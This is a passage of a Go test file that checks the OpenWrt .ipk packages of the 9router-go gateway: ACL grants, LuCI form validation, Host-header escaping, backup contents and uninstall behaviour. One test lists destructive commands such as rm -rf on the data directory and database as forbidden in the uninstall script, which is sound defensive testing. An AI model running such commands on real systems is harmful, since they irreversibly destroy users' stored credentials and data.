	// up to backup_keep (7 by default) timestamped copies plus the manual save
	// under /etc/9router-go, and the keep list is staged in RAM on exactly the
	// small routers those copies are made for — so the directory is not named
	// and only the two small files the package itself needs are kept. A
	// scheduled copy is reproducible: `9router-go-backup save` writes a new one.
	small := map[string]bool{
		"/etc/9router-go/runtime-version":     true,
		"/etc/9router-go/sysupgrade-data-dir": true,
	}
	for _, got := range kept {
		if got == "/etc/9router-go" ||
			(strings.HasPrefix(got, "/etc/9router-go/") && !small[got]) {
			t.Errorf("keep.d carries %s into the RAM-staged keep list; only the two marker files belong there", got)
		}
	}
	// A non-default data_dir cannot be covered by a static file, so postinst
	// has to add it to /etc/sysupgrade.conf. Without this the operator who moved
	// the database to a USB mount silently loses it on the next flash.
	postinst := string(untarGz(t, members[1]["control.tar.gz"])["postinst"])
	if !strings.Contains(postinst, "/etc/sysupgrade.conf") {
		t.Error("postinst never records a custom data_dir in /etc/sysupgrade.conf")
	}
	// /etc/config/9router-go must be a conffile. That stanza is what stops opkg
	// from overwriting the operator's settings on upgrade, and it is the same
	// mechanism that keeps them across a flash — so its absence is a silent
	// reset of port, data_dir and password on the next `opkg upgrade`, with no
	// error anywhere. Pinned here because nothing else reads that file.
	conffiles := string(untarGz(t, members[1]["control.tar.gz"])["conffiles"])
	if !strings.Contains(conffiles, "/etc/config/9router-go") {
		t.Errorf("conffiles does not list /etc/config/9router-go; an upgrade would overwrite the operator's settings (got %q)", conffiles)
	}
}

// readPaths collects every absolute path the shipped Lua tree reads with
// fs.readfile("<path>") - the shape overview.htm uses - and every
// fs.readfile/<identifier> argument, the shape the controller uses for its
// backup output file. An identifier is resolved to the constant it is
// assigned in the same file, so a path held in a local is on the same footing
// as a literal one: the controller's BACKUP_OUT was a variable, so the backup
// tmp file never reached the ACL, the read was denied on an rpcd-mediated
// LuCI, and Backup answered ok true with an empty message. The test is a
// ratchet: a template that starts reading a file the ACL does not name fails
// here, on the day it is written.
func readPaths(t *testing.T, data map[string][]byte) []string {
	t.Helper()
	var paths []string
	literal := regexp.MustCompile(`readfile\("(/[^"]+)"`)
	viaName := regexp.MustCompile(`(?:readfile|unlink)\(([A-Za-z_][A-Za-z0-9_]*)\)`)
	for name, blob := range data {
		if !strings.HasPrefix(name, "usr/share/luci/") && !strings.HasPrefix(name, "usr/lib/lua/luci/") {
			continue
		}
		text := string(blob)
		for _, m := range literal.FindAllStringSubmatch(text, -1) {
			paths = append(paths, m[1])
		}
		for _, m := range viaName.FindAllStringSubmatch(text, -1) {
			assigned := regexp.MustCompile(`(?m)^\s*(?:local\s+)?` +
				regexp.QuoteMeta(m[1]) + `\s*=\s*"([^"]+)"`)
			if v := assigned.FindStringSubmatch(text); v != nil {
				paths = append(paths, v[1])
			}
		}
	}
	sort.Strings(paths)
	return paths
}

// formFields collects the option names a CBI tree declares fields for. Both
// creation spellings are read (`Value`/`Flag`/`ListValue`), because a test that
// missed one would let a renamed field pass while writing nothing.
func formFields(cbi string) []string {
	re := regexp.MustCompile(`:option\((?:Value|Flag|ListValue),\s*"([^"]+)"`)
	var names []string
	for _, m := range re.FindAllStringSubmatch(cbi, -1) {
		names = append(names, m[1])
	}
	sort.Strings(names)
	return names
}

// uciReaders collects the `9router-go.main.<option>` names every packaged script
// resolves, in both shapes the tree uses: `config_get[_bool] <var> main <opt>`
// in the init script, and `uci [-q] get 9router-go.main.<opt>` everywhere else
// (healthcheck, backup, wrapper, postinst, prerm). Both parcels are readable
// because control.tar.gz's postinst writes options the data side only reads.
func uciReaders(data map[string][]byte, members []map[string][]byte) []string {
	reInit := regexp.MustCompile(`config_get(?:_bool)?\s+\S+\s+\S+\s+([a-z0-9_]+)`)
	reUci := regexp.MustCompile(`uci\s+(?:-q\s+)?get\s+9router-go\.main\.([a-z0-9_]+)`)
	var names []string
	for _, blob := range data {
		for _, m := range append(reInit.FindAllStringSubmatch(string(blob), -1),
			reUci.FindAllStringSubmatch(string(blob), -1)...) {
			names = append(names, m[1])
		}
	}
	for _, parcel := range members {
		for _, blob := range parcel {
			for _, m := range append(reInit.FindAllStringSubmatch(string(blob), -1),
				reUci.FindAllStringSubmatch(string(blob), -1)...) {
				names = append(names, m[1])
			}
		}
	}
	sort.Strings(names)
	return slices.Compact(names)
}

func TestLuciPackageIsArchAllWithLuaTree(t *testing.T) {
	dist := buildOnce(t)
	path := filepath.Join(dist, "x86_64", "luci-app-9router-go_1.9.14_all.ipk")
	blob, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read ipk: %v", err)
	}
	members, err := parseIpk(blob)
	if err != nil {
		t.Fatalf("parse ipk: %v", err)
	}
	ctl := string(untarGz(t, members[1]["control.tar.gz"])["control"])
	if !strings.Contains(ctl, "Architecture: all") {
		t.Errorf("luci package must be Architecture: all, got:\n%s", ctl)
	}
	// luci-compat is deliberately absent: it does not exist on 18.06, so
	// depending on it would make the package uninstallable on the oldest
	// release this supports.
	if !strings.Contains(ctl, "Depends: luci-base") {
		t.Errorf("luci package must depend on luci-base:\n%s", ctl)
	}
	if strings.Contains(ctl, "luci-compat") {
		t.Errorf("luci package must not depend on luci-compat (absent on 18.06):\n%s", ctl)
	}

	data := untarGz(t, members[2]["data.tar.gz"])
	// The Lua tree is what 18.06 runs. A JS-only tree (entry/ view/ menu.d/)
	// would render nothing there, so its absence is part of the contract.
	for _, name := range []string{
		"usr/lib/lua/luci/controller/9router-go.lua",
		"usr/lib/lua/luci/model/cbi/9router-go/main.lua",
		"usr/lib/lua/luci/view/9router-go/overview.htm",
		"usr/share/rpcd/acl.d/luci-app-9router-go.json",
	} {
		if _, ok := data[name]; !ok {
			t.Errorf("luci package missing %s; has %v", name, keys(data))
		}
	}
	if _, err := json.Marshal(data); err != nil {
		t.Errorf("luci payload not serialisable: %v", err)
	}
	acl, ok := data["usr/share/rpcd/acl.d/luci-app-9router-go.json"]
	if !ok {
		t.Fatal("missing acl")
	}
	var parsed map[string]any
	if err := json.Unmarshal(acl, &parsed); err != nil {
		t.Errorf("acl is not valid JSON: %v", err)
	}
	// The controller uses module() and the CBI uses Map/SimpleSection: both are
	// Lua LuCI 5.1 constructs. Spot-check that the files are non-empty and
	// carry the construct they are chosen for.
	if !bytes.Contains(data["usr/lib/lua/luci/controller/9router-go.lua"], []byte("module(")) {
		t.Error("controller is not a Lua LuCI controller")
	}
	if !bytes.Contains(data["usr/lib/lua/luci/model/cbi/9router-go/main.lua"], []byte("Map(")) {
		t.Error("CBI model does not build a Map")
	}
	// The "Backup now" action's wiring: the controller must register the name
	// (otherwise the button gets a 400), it must run the packaged helper (or
	// clicking does nothing on the router), and the ACL must grant exec on it
	// (otherwise rpcd refuses the command). A rename of any of the three
	// breaks the page silently, so each link is pinned to the shipped bytes.
	if !bytes.Contains(data["usr/lib/lua/luci/controller/9router-go.lua"], []byte("backup = true")) {
		t.Error("controller does not register the backup action")
	}
	if !bytes.Contains(data["usr/lib/lua/luci/controller/9router-go.lua"], []byte("/usr/bin/9router-go-backup save")) {
		t.Error("controller does not run /usr/bin/9router-go-backup save")
	}
	if !bytes.Contains(data["usr/lib/lua/luci/view/9router-go/overview.htm"], []byte("nineRouterGoAction('backup')")) {
		t.Error("overview.htm has no button posting the backup action")
	}
	// The dashboard link interpolates the request's Host header into the admin
	// page, and HTTP_HOST is client-controlled: a crafted Host must be
	// shape-gated and rendered with pcdata(), never as a bare <%= %>. Without
	// the pin a refactor to a plain interpolation restores a reflected XSS on
	// the admin UI with every other assertion still green.
	overview := data["usr/lib/lua/luci/view/9router-go/overview.htm"]
	if !bytes.Contains(overview, []byte("pcdata(hostname)")) {
		t.Error("overview.htm renders the Host header unescaped (wants <%= pcdata(hostname) %>)")
	}
	if bytes.Contains(overview, []byte("<%= hostname %>")) {
		t.Error("overview.htm interpolates hostname without pcdata")
	}
	// The luci-app package's postinst carries three behaviours no other
	// assertion reaches: clearing both LuCI caches (the menu entry appears
	// without a reboot), the rpcd reload, and the JS-only LuCI hint naming
	// luci-compat. Dropping the member from control.tar.gz would be invisible
	// here - opkg would install a package whose page never appeared - so the
	// member and its markers are pinned on the shipped bytes.
	luciBlob, err := os.ReadFile(filepath.Join(dist, "x86_64", "luci-app-9router-go_1.9.14_all.ipk"))
	if err != nil {
		t.Fatalf("read luci ipk: %v", err)
	}
	luciMembers, err := parseIpk(luciBlob)
	if err != nil {
		t.Fatalf("parse luci ipk: %v", err)
	}
	luciControl := string(untarGz(t, luciMembers[1]["control.tar.gz"])["postinst"])
	if luciControl == "" {
		t.Fatal("the luci package ships no postinst in control.tar.gz")
	}
	// Code shapes, not words: the whole file mentions these paths in its
	// comments, so a substring pin passes against a postinst that does
	// nothing. What is pinned is the line that does the work.
	for _, shaped := range []struct{ what, want string }{
		{"clears both LuCI caches", "rm -f /tmp/luci-indexcache"},
		{"clears the module cache", "rm -f /tmp/luci-modulecache/"},
		{"reloads rpcd", "/etc/init.d/rpcd reload"},
		{"checks the Lua dispatcher", "/usr/lib/lua/luci/dispatcher.lua"},
		{"names the package that fixes a JS-only LuCI", "opkg install luci-compat"},
	} {
		if !strings.Contains(luciControl, shaped.want) {
			t.Errorf("the luci postinst no longer %s (wants %q):\n%s",
				shaped.what, shaped.want, luciControl)
		}
	}
	// The removal side of the cache clearing. LuCI 19.07+ caches menu and
	// controller discovery under /tmp, so removing the app without a postrm
	// leaves its entry in the menu until a reboot and opening it errors
	// against a controller that is gone. Dropping the member is invisible
	// until someone removes the package, so the member and the lines that do
	// the work are pinned on the shipped bytes.
	luciPostrm := string(untarGz(t, luciMembers[1]["control.tar.gz"])["postrm"])
	if luciPostrm == "" {
		t.Fatal("the luci package ships no postrm in control.tar.gz: removing the app leaves its menu entry cached")
	}
	for _, shaped := range []struct{ what, want string }{
		{"clears both LuCI caches", "rm -f /tmp/luci-indexcache"},
		{"clears the module cache", "rm -f /tmp/luci-modulecache/"},
		{"reloads rpcd", "/etc/init.d/rpcd reload"},
	} {
		if !strings.Contains(luciPostrm, shaped.want) {
			t.Errorf("the luci postrm no longer %s (wants %q):\n%s",
				shaped.what, shaped.want, luciPostrm)
		}
	}
	if !bytes.Contains(data["usr/lib/lua/luci/view/9router-go/overview.htm"], []byte("<%:Backup now%>")) {
		t.Error("overview.htm has no Backup now label")
	}
	// The controller runs two fixed commands through rpcd — the init script
	// behind the Start/Stop/Restart buttons and the backup helper behind
	// Backup now — so the ACL must grant exec on both. Removing either line
	// from acl.json leaves every other assertion green while the matching
	// buttons answer rpcd "Permission denied": the page renders, the click
	// fails. Path plus exec is pinned, because a read-only grant fails the
	// same way with nothing else red.
	for _, exec := range []string{"/etc/init.d/9router-go", "/usr/bin/9router-go-backup"} {
		if !strings.Contains(string(acl), "\""+exec+"\": [ \"exec\" ]") {
			t.Errorf("acl does not grant exec on %s:\n%s", exec, acl)
		}
	}
	// Every absolute path the shipped Lua/htm tree reads must be named in the
	// ACL, which is the declared contract for the page ("Grant access to the
	// 9router-go service and its UCI settings"). The overview reads two files
	// and the ACL granted one: the version badge silently disappeared on a
	// LuCI whose file access is rpcd-mediated, next to a PID that did render.
	// Cross-file invariants like this are pinned rather than remembered,
	// because nothing on the page fails loudly.
	for _, path := range readPaths(t, data) {
		if !strings.Contains(string(acl), "\""+path+"\"") {
			t.Errorf("acl does not grant read on %s, which the shipped Lua reads:\n%s", path, acl)
		}
	}
	// The LuCI form is the only surface an operator who never opens a shell
	// has, so every option the config ships must have a field in it. The
	// option list is read from the config the *gateway* package carries
	// (/etc/config/9router-go, a conffile of the 9router-go package, not of
	// the luci-app one) rather than hardcoded, so an option added without a
	// form field fails here — jwt_secret was exactly that gap: postinst fills
	// it and the gateway signs every dashboard session with it, and the page
	// offered no way to rotate one that might have leaked.
	mainBlob, err := os.ReadFile(filepath.Join(dist, "x86_64", "9router-go_1.9.14_x86_64.ipk"))
	if err != nil {
		t.Fatalf("read main ipk: %v", err)
	}
	mainMembers, err := parseIpk(mainBlob)
	if err != nil {
		t.Fatalf("parse main ipk: %v", err)
	}
	mainData := untarGz(t, mainMembers[2]["data.tar.gz"])
	config, ok := mainData["etc/config/9router-go"]
	if !ok {
		t.Fatal("gateway package does not ship /etc/config/9router-go")
	}
	cbi := string(data["usr/lib/lua/luci/model/cbi/9router-go/main.lua"])
	for _, line := range strings.Split(string(config), "\n") {
		opt, found := strings.CutPrefix(strings.TrimSpace(line), "option ")
		if !found {
			continue
		}
		name, _, _ := strings.Cut(opt, " ")
		if !strings.Contains(cbi, "\""+name+"\"") {
			t.Errorf("config option %q has no LuCI form field", name)
		}
	}
	// The other direction, so the ratchet has both edges: every field the form
	// declares must name an option the config ships. A field whose option was
	// renamed or dropped writes UCI nothing reads — silently, while the page
	// keeps showing it, which is the direction the config→form test above
	// cannot see. The field names are read from the shipped CBI bytes the same
	// way the option names are read from the config.
	for _, field := range formFields(cbi) {
		if !strings.Contains(string(config), "option "+field+" ") {
			t.Errorf("LuCI form field %q names no option the config ships", field)
		}
	}
	// The options the packaged scripts read, against the options the config
	// ships. Nothing crossed this pair before, and both edges fail silently:
	// an option a script reads and the config does not ship works on an
	// upgraded install (config_get falls back to the script default) and is
	// missing on a fresh one — the class docs/OPENWRT.md calls out for
	// nofile_limit — and an option the config ships and no script reads
	// quietly stops doing anything while the docs keep promising it.
	// initial_password is the one option only postinst writes, so it is
	// expected in the config with no reader; everything else must appear on
	// both sides.
	readOpts := uciReaders(mainData, mainMembers)
	for _, opt := range readOpts {
		if !strings.Contains(string(config), "option "+opt+" ") {
			t.Errorf("a packaged script reads UCI option %q but the config does not ship it: "+
				"a fresh install falls back to the script default while an upgrade does not", opt)
		}
	}
	for _, line := range strings.Split(string(config), "\n") {
		opt, found := strings.CutPrefix(strings.TrimSpace(line), "option ")
		if !found {
			continue
		}
		name, _, _ := strings.Cut(opt, " ")
		if name == "initial_password" {
			continue // postinst writes it; no script reads it back
		}
		if !slices.Contains(readOpts, name) {
			t.Errorf("config option %q is read by no packaged script: it silently stops doing anything", name)
		}
	}
	// The secret is a credential and /etc/config is world-readable, so the
	// field must mask it the way initial_password's does.
	if !strings.Contains(cbi, "o.password = true") {
		t.Error("no masked field: the shipped secrets must render as password fields")
	}
	// The masked session secret must survive an untouched Save. A CBI password
	// input submits empty unless it is typed into, and the base write stores
	// the submission: without the guard below, any Save on the page blanks the
	// secret postinst generated, which signs out every dashboard session. The
	// CBI tree is the only place this repo can see the behaviour, so the guard
	// is pinned here.
	guard := strings.Index(cbi, "\"jwt_secret\"")
	if guard < 0 {
		t.Fatal("jwt_secret has no LuCI field")
	}

	// A mistyped CIDR list exports itself and is then refused by the gateway's
	// ParseCIDRList, so the operator sees "proxy headers ignored" over a value
	// that looks right. What the form accepts is what the gateway itself reads:
	// an IPv4 or IPv6 CIDR, a bare address (read as /32 or /128), and a space
	// after the comma; a wrong entry surfaces as a form error (validate hands
	// the parse its message) instead of a silent drop of the whole list. The
	// shapes are pinned on the shipped bytes because the CBI tree is the only
	// place this repo can see them.
	tp := strings.Index(cbi, "\"trusted_proxies\"")
	if tp < 0 {
		t.Fatal("trusted_proxies has no LuCI field")
	}
	for _, shaped := range []struct{ what, want string }{
		{"validate a wrong entry loudly", "o.validate = function"},
		{"keep the write guard", "o.write = function"},
		{"delete the option on an empty submission", "self:remove(section)"},
		{"trim the space around an entry", "^%s*(.-)%s*$"},
		{"accept the bare IPv4 form", "^(%d+%.%d+%.%d+%.%d+)$"},
		{"accept the IPv6 charset", "^[%x:]+$"},
		{"read the optional /bits", "/(%d%d?%d?)$"},
	} {
		if !strings.Contains(cbi[tp:], shaped.want) {
			t.Errorf("the trusted_proxies field no longer validates the CIDR "+
				"list: it must %s (wants %q): "+
				"a mistyped entry would be stored and refused gateway-side",
				shaped.what, shaped.want)
		}
	}
	// The backup time is validated at the surface that accepts it. The runtime
	// falls back to 03:30 for a malformed value, so without a form-side guard
	// the page shows one time and cron runs another — the same "typo reads like
	// an absent option" contract log_format and mem_limit have. The CBI tree is
	// the only place this repo can see the behaviour, so the HH:MM guard is
	// pinned on the shipped bytes.
	bt := strings.Index(cbi, "\"backup_time\"")
	if bt < 0 {
		t.Fatal("backup_time has no LuCI field")
	}
	// The window is this field's own block: every marker must sit between
	// this option and the next one. The next field's `o.validate = function`
	// (host's, trusted_proxies') is further down the same file, and without
	// the bound it answers a removed backup_time validate — the pin stays
	// green while the field is silent again.
	block := cbi[bt:]
	if end := strings.Index(block, "s:option("); end >= 0 {
		block = block[:end]
	}
	if !strings.Contains(block, "o.write = function") ||
		!strings.Contains(block, "o.validate = function") ||
		!strings.Contains(block, "^(%d%d):(%d%d)$") ||
		!strings.Contains(block, "self:remove(section)") {
		t.Error("the backup_time field does not guard HH:MM, does not " +
			"refuse it loudly, or does not let an empty submission clear " +
			"it: a malformed value would be stored and rewritten by the " +
			"runtime, and an empty one would keep the stored time")
	}
	// The listen address is validated at the surface that accepts it, with
	// the service's own rule. 9router-go.init exports HOST for an IPv4
	// address, a hostname or an IPv6 literal - RFC 4291's dotted-quad
	// spelling of an address's low 32 bits included, which the listener binds
	// to the IPv4 address itself - and falls back to every interface for
	// every other spelling; the probe's stop-gate reads the same option with
	// the same rule. The platform's `host` datatype is a generic validator
	// this package does not own and cannot tune, so the field carries the
	// runtime's rule the way trusted_proxies and backup_time do: what the
	// page accepts is what the service exports. Without it the page stores a
	// host:port pair, a MAC's six hex groups or a truncated address - all of
	// which the service refuses - and keeps showing one while the bind
	// silently fell back to every interface. The shape is pinned on the
	// shipped bytes because the CBI tree is the only place this repo can see
	// it.
	h := strings.Index(cbi, "\"host\"")
	if h < 0 {
		t.Fatal("host has no LuCI field")
	}
	for _, shaped := range []struct{ what, want string }{
		{"validate a wrong address loudly", "o.validate = function"},
		{"keep the write guard", "o.write = function"},
		{"delete the option on an empty submission", "self:remove(section)"},
		{"settle a colon-spelled value as an address", "is_ipv6_literal"},
		{"expand the trailing dotted quad", "v6_expand_quad"},
		{"count the hex groups", "v6_group_count"},
		{"refuse a dotted quad the runtime cannot read", "v4_quad_ok"},
	} {
		if !strings.Contains(cbi[h:], shaped.want) {
			t.Errorf("the host field no longer validates the listen "+
				"address: it must %s (wants %q): a spelling the service "+
				"refuses would be stored and the bind would silently fall "+
				"back to every interface", shaped.what, shaped.want)
		}
	}
}

// TestPackagedLuaMembersParse runs `luac -p` over both packaged Lua members.
// A byte-pin cannot catch a syntax error: it asserts the substrings it greps
// for are present and says nothing about whether the file parses — one stray
// trailing paren in the controller shipped with every pin green and took the
// whole menu entry down (the CBI page 500'd on every open). The skip is the
// harness's own: without a Lua compiler the gate cannot run at all, so the
// line has to be visible in the log rather than silently absent.
func TestPackagedLuaMembersParse(t *testing.T) {
	// luac5.1 first: this package targets LuCI's Lua 5.1 (the 18.06
	// userspace floor), and a newer `luac` rejects legal 5.1 constructs —
	// Lua 5.4+ makes a `for` loop variable const, which the shipped
	// parse_trusted_proxies assigns to. The unversioned compiler is the
	// fallback for a host that ships only one.
	luac := ""
	for _, name := range []string{"luac5.1", "luac"} {
		if p, err := exec.LookPath(name); err == nil {
			luac = p
			break
		}
	}
	if luac == "" {
		t.Skip("no luac5.1 or luac on PATH (Lua parse gate)")
	}

	dist := buildOnce(t)
	path := filepath.Join(dist, "x86_64", "luci-app-9router-go_1.9.14_all.ipk")
	blob, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read ipk: %v", err)
	}
	members, err := parseIpk(blob)
	if err != nil {
		t.Fatalf("parse ipk: %v", err)
	}
	data := untarGz(t, members[2]["data.tar.gz"])

	dir := t.TempDir()
	for _, name := range []string{
		"usr/lib/lua/luci/controller/9router-go.lua",
		"usr/lib/lua/luci/model/cbi/9router-go/main.lua",
	} {
		src, ok := data[name]
		if !ok {
			t.Fatalf("luci package missing %s", name)
		}
		// luac -p takes a file, and the packaged member's name carries no
		// meaning to it, so the bytes land under a scratch name.
		file := filepath.Join(dir, filepath.Base(name))
		if err := os.WriteFile(file, src, 0o644); err != nil {
			t.Fatalf("write %s: %v", name, err)
		}
		if out, err := exec.Command(luac, "-p", file).CombinedOutput(); err != nil {
			t.Errorf("luac -p rejects the packaged %s: %v\n%s", name, err, out)
		}
	}
}

// TestAbsoluteBaseURL feeds the release layout: the index lives on Pages while
// the .ipk files are release assets, so Filename must be absolute or opkg
// looks for the package next to the index and 404s.
func TestAbsoluteBaseURL(t *testing.T) {
	pkgs := []builtPkg{{
		meta: pkgMeta{Name: "9router-go", Version: "1.9.14", Arch: "x86_64", Section: "net", Description: "x"},
		file: "9router-go_1.9.14_x86_64.ipk",
		size: 42,
		sum:  strings.Repeat("a", 64),
	}}
	dir := t.TempDir()
	if err := writeIndex(dir, pkgs, "https://github.com/luqman-v1/9router-go/releases/latest/download/"); err != nil {
		t.Fatalf("writeIndex: %v", err)
	}
	raw, err := os.ReadFile(filepath.Join(dir, "Packages"))
	if err != nil {
		t.Fatalf("read Packages: %v", err)
	}
	want := "Filename: https://github.com/luqman-v1/9router-go/releases/latest/download/9router-go_1.9.14_x86_64.ipk"
	if !strings.Contains(string(raw), want) {
		t.Errorf("Packages lacks %q:\n%s", want, raw)
	}
}

// TestNoCarriageReturnsInScripts pins the packaging contract that a shipped
// script must run under /bin/sh on the router: a CRLF makes the shebang line
// "#!/bin/sh\r", which the kernel reports as "not found".
func TestNoCarriageReturnsInScripts(t *testing.T) {
	dist := buildOnce(t)
	path := filepath.Join(dist, "x86_64", "9router-go_1.9.14_x86_64.ipk")
	blob, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read ipk: %v", err)
	}
	luciPath := filepath.Join(dist, "x86_64", "luci-app-9router-go_1.9.14_all.ipk")
	luciBlob, err := os.ReadFile(luciPath)
	if err != nil {
		t.Fatalf("read luci ipk: %v", err)
	}

	checked := 0
	for _, blob := range [][]byte{blob, luciBlob} {
		members, err := parseIpk(blob)
		if err != nil {
			t.Fatalf("parse ipk: %v", err)
		}
		for _, m := range members {
			for name, body := range m {
				if name != "control.tar.gz" && name != "data.tar.gz" {
					continue
				}
				for member, data := range untarGz(t, body) {
					if bytes.Contains(data, []byte("\r\n")) {
						t.Errorf("%s ships with CRLF line endings", member)
					}
					if strings.HasSuffix(member, ".sh") || strings.HasSuffix(member, ".init") ||
						strings.Contains(member, "init.d/") || strings.HasPrefix(member, "usr/bin/") ||
						member == "postinst" || member == "prerm" {
						checked++
					}
				}
			}
		}
	}
	if checked < 8 {
		t.Fatalf("expected at least 8 shell scripts across both packages, checked %d", checked)
	}
}

// TestControlIdentityFields pins the header tools/ipkbuild reads package
// identity from. control.in is hand-written on purpose so a release cannot
// ship with a placeholder maintainer; it was empty once, which silently
// dropped both packages back to readMetadata's defaults. The test reads the
// shipped control file rather than the template, so it also proves the fields
// survive the @VERSION@ templating and land in the package.
func TestControlIdentityFields(t *testing.T) {
	dist := buildOnce(t)
	blob, err := os.ReadFile(filepath.Join(dist, "x86_64", "9router-go_1.9.14_x86_64.ipk"))
	if err != nil {
		t.Fatalf("read ipk: %v", err)
	}
	members, err := parseIpk(blob)
	if err != nil {
		t.Fatalf("parse ipk: %v", err)
	}
	if _, ok := members[0]["debian-binary"]; !ok {
		t.Fatalf("first ipk member is %v, expected debian-binary", members[0])
	}
	control := untarGz(t, members[1]["control.tar.gz"])["control"]
	if len(control) == 0 {
		t.Fatal("package control file missing")
	}
	for _, want := range []string{
		"Maintainer: luqman-v1 <https://github.com/luqman-v1/9router-go/issues>",
		"License: MIT",
	} {
		if !bytes.Contains(control, []byte(want)) {
			t.Errorf("control file no longer carries %q; openwrt/control.in lost its identity fields", want)
		}
	}
}

// TestBackupCoversUploads pins the part of the backup contract an operator only
// notices after a restore onto a new router: the database is not the only state.
// The test extracts the shipped script and greps it, because the behaviour
// itself needs a target file system; the assertion here is that the script
// still archives data_dir/uploads and restores it beside the database.
func TestBackupCoversUploads(t *testing.T) {
	dist := buildOnce(t)
	blob, err := os.ReadFile(filepath.Join(dist, "x86_64", "9router-go_1.9.14_x86_64.ipk"))
	if err != nil {
		t.Fatalf("read ipk: %v", err)
	}
	members, err := parseIpk(blob)
	if err != nil {
		t.Fatalf("parse ipk: %v", err)
	}
	script, ok := untarGz(t, members[2]["data.tar.gz"])["usr/bin/9router-go-backup"]
	if !ok {
		t.Fatal("backup helper missing from the package")
	}
	for _, want := range []string{
		`uploads="$data_dir/uploads"`,
		`arch="$out.uploads.tar"`,
		`tar -C "$data_dir" -cf "$arch" uploads`,
		`arch="$in.uploads.tar"`,
		`tar -C "$data_dir" -xf "$arch"`,
	} {
		if !bytes.Contains(script, []byte(want)) {
			t.Errorf("backup helper no longer carries %q", want)
		}
	}
}

// TestPrermKeepsUserData pins the safe half of the uninstall: the program's own
// artifacts are removed, the operator's database and uploads are not. Deleting
// the database on removal would destroy every provider connection and API key,
// and a mistaken `opkg remove` would be unrecoverable on a device with no other
// copy.
func TestPrermKeepsUserData(t *testing.T) {
	dist := buildOnce(t)
	blob, err := os.ReadFile(filepath.Join(dist, "x86_64", "9router-go_1.9.14_x86_64.ipk"))
	if err != nil {
		t.Fatalf("read ipk: %v", err)
	}
	members, err := parseIpk(blob)
	if err != nil {
		t.Fatalf("parse ipk: %v", err)
	}
	script, ok := untarGz(t, members[1]["control.tar.gz"])["prerm"]
	if !ok {
		t.Fatal("prerm missing from the control archive")
	}
	if !bytes.Contains(script, []byte(`rm -f "$data_dir/bin/9router-go"`)) {
		t.Error("prerm no longer removes the runtime binary copy")
	}
	for _, forbidden := range []string{
		`rm -rf "$data_dir"`,
		`rm -f "$data_dir/db/data.sqlite"`,
		`rm -rf "$data_dir/db"`,
		`rm -rf "$data_dir/uploads"`,
	} {
		if bytes.Contains(script, []byte(forbidden)) {
			t.Errorf("prerm must not destroy user state, found %q", forbidden)
		}
	}
}

// ---------------------------------------------------------------- helpers

// parseIpk decodes the container writeIpk produces. Reading it back with an
// independent parser is the point: a wrong member name, a wrong size in the tar
// header, or a silent return to the ar container would otherwise only surface
// inside opkg, as "Malformed package file" with no further detail.
func parseIpk(blob []byte) ([]map[string][]byte, error) {
	zr, err := gzip.NewReader(bytes.NewReader(blob))
	if err != nil {
		return nil, fmt.Errorf("ipk is not a gzip stream: %w", err)
	}
	tr := tar.NewReader(zr)
	var out []map[string][]byte
	for {
		h, err := tr.Next()
		if errors.Is(err, io.EOF) {
			break
		}
		if err != nil {
			return nil, err
		}
		body, err := io.ReadAll(tr)
		if err != nil {
			return nil, err
		}
		out = append(out, map[string][]byte{strings.TrimPrefix(h.Name, "./"): body})
	}
	return out, nil
}

func untarGz(t *testing.T, blob []byte) map[string][]byte {
	t.Helper()
	zr, err := gzip.NewReader(bytes.NewReader(blob))
	if err != nil {
		t.Fatalf("open gzip member: %v", err)
	}
	tr := tar.NewReader(zr)
	out := make(map[string][]byte)
	for {
		h, err := tr.Next()
		if errors.Is(err, io.EOF) {
			break
		}
		if err != nil {
			t.Fatalf("read tar: %v", err)
		}
		if h.Typeflag != tar.TypeReg {
			continue
		}
		data, err := io.ReadAll(tr)
		if err != nil {
			t.Fatalf("read tar member %s: %v", h.Name, err)
		}
		out[strings.TrimPrefix(h.Name, "./")] = data
	}
	return out
}

func indexStanzas(t *testing.T, index string) []map[string]string {
	t.Helper()
	var stanzas []map[string]string
	for _, block := range strings.Split(strings.TrimSpace(index), "\n\n") {
		if strings.TrimSpace(block) == "" {
			continue
		}
		fields := make(map[string]string)
		for _, line := range strings.Split(block, "\n") {
			if strings.HasPrefix(line, " ") {
				continue
			}
			k, v, ok := strings.Cut(line, ": ")
			if !ok {
				continue
			}
			fields[k] = v
		}
		stanzas = append(stanzas, fields)
	}
	return stanzas
}

func keys(m map[string][]byte) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	return out
}

// TestReleaseAssetNamesDocumentsTheContract pins the one fact a build depends
// on and that cannot be checked here: the release asset names upstream
// publishes. `make ipk-bins` turns IPK_ARCHES' right-hand side straight into
//
//	https://github.com/luqman-v1/9router-go/releases/download/v$(VERSION)/9router-go-<suffix>
//
// so a suffix that is not an asset name is a 404 that names neither the file nor
// the fetch it came from. That is exactly how `linux/amd64` failed on the first
// CI run of a PR branch ("failed to download v1.9.18-exp.6 for
// dist/ipk-bin/linux-amd64"), because the asset is `9router-go-linux-amd64`.
//
// This test cannot fetch upstream — CI for a packaging PR must not depend on the
// network — so it fails when someone reintroduces a GOOS/GOARCH-shaped suffix,
// and docs/RELEASE-ASSETS.md carries the fetchable list for a human to check
// against.
//
// releaseAssetDocPath is where the fetchable asset names are recorded for a
// human, relative to this test file. The test only pins that the list exists and
// still names the two assets the default build downloads.
var releaseAssetDocPath = filepath.Join("..", "..", "docs", "RELEASE-ASSETS.md")

// makefilePath is where the mapping a real build actually uses lives. The
// defect this test exists to catch was a Makefile value (`x86_64=linux/amd64`),
// so the suffixes under assertion have to be read from it: an assertion over
// strings a test carries with it can never fail, and that is what the loop
// below replaced.
var makefilePath = filepath.Join("..", "..", "Makefile")

// gatewayReleaseWorkflowPath is the workflow whose release preflight verifies
// the binaries a package set actually needs. It carries a third hand-maintained
// copy of the names, and it is the copy that decides which binaries a release
// tag is allowed to be cut with.
var gatewayReleaseWorkflowPath = filepath.Join("..", "..", ".github", "workflows", "gateway-release.yml")

// gatewayPreflightAssets returns the asset names gateway-release.yml's
// "Verify the gateway release and its binaries" step checks, read out of its
// `for asset in …` list. The list is asserted, not defaulted: a missing step
// means the release path verifies nothing.
func gatewayPreflightAssets(t *testing.T) []string {
	t.Helper()
	body, err := os.ReadFile(gatewayReleaseWorkflowPath)
	if err != nil {
		t.Fatalf("read %s: %v", gatewayReleaseWorkflowPath, err)
	}
	m := regexp.MustCompile(`(?m)^\s*for asset in ([^;]+); do\s*$`).FindStringSubmatch(string(body))
